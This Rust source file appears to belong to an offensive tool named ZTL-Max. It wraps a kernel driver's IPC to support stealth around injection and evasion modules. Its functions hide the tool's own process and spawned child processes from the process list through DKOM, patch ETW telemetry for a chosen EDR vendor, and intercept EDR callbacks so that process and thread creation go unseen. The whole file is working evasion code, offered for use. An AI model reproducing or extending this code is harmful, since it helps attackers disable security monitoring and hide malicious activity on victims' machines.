//! ZTL-Max Kernel IPC — client-side interface for communicating with the kernel driver
//!
//! This mirrors the IPC protocol defined in `ztl_ai::agent::driver::ipc` but
//! provides the ZTL-Max-side wrapper that maps higher-level stealth operations
//! to concrete IOCTL or eBPF map writes.

use ztl_ai::agent::driver::KernelDriver;
use log::{info, warn, debug};

/// Apply kernel protections before executing a sensitive evasion module.
/// Call this wrapper around any module that spawns new memory allocations
/// or threads that EDR would monitor.
pub fn apply_pre_exec_protections(driver: &KernelDriver, edr_vendor: u8) {
    if !driver.caps.loaded { return; }

    // 1. Hide our own process from the process list
    if driver.caps.dkom_available {
        if driver.hide_self() {
            info!("[kernel-ipc] process hidden from list");
        } else {
            warn!("[kernel-ipc] process hide failed");
        }
    }

    // 2. Disable EDR's ETW telemetry for this vendor
    if driver.caps.etw_patch_available {
        if driver.patch_etw(edr_vendor) {
            info!("[kernel-ipc] ETW patched for vendor {}", edr_vendor);
        } else {
            warn!("[kernel-ipc] ETW patch failed for vendor {}", edr_vendor);
        }
    }

    // 3. Register callback intercept so EDR won't see process/thread creation
    if driver.caps.edr_intercept {
        if driver.intercept_edr(edr_vendor) {
            info!("[kernel-ipc] EDR callback intercepted for vendor {}", edr_vendor);
        } else {
            debug!("[kernel-ipc] EDR intercept unavailable for vendor {}", edr_vendor);
        }
    }
}

/// Hide a child process spawned during an injection operation.
pub fn hide_child_process(driver: &KernelDriver, pid: u32) -> bool {
    if !driver.caps.dkom_available { return false; }
    let ok = driver.hide_process(pid);
    if ok {
        info!("[kernel-ipc] child process {} hidden", pid);
    } else {
        warn!("[kernel-ipc] failed to hide child process {}", pid);
    }
    ok
}
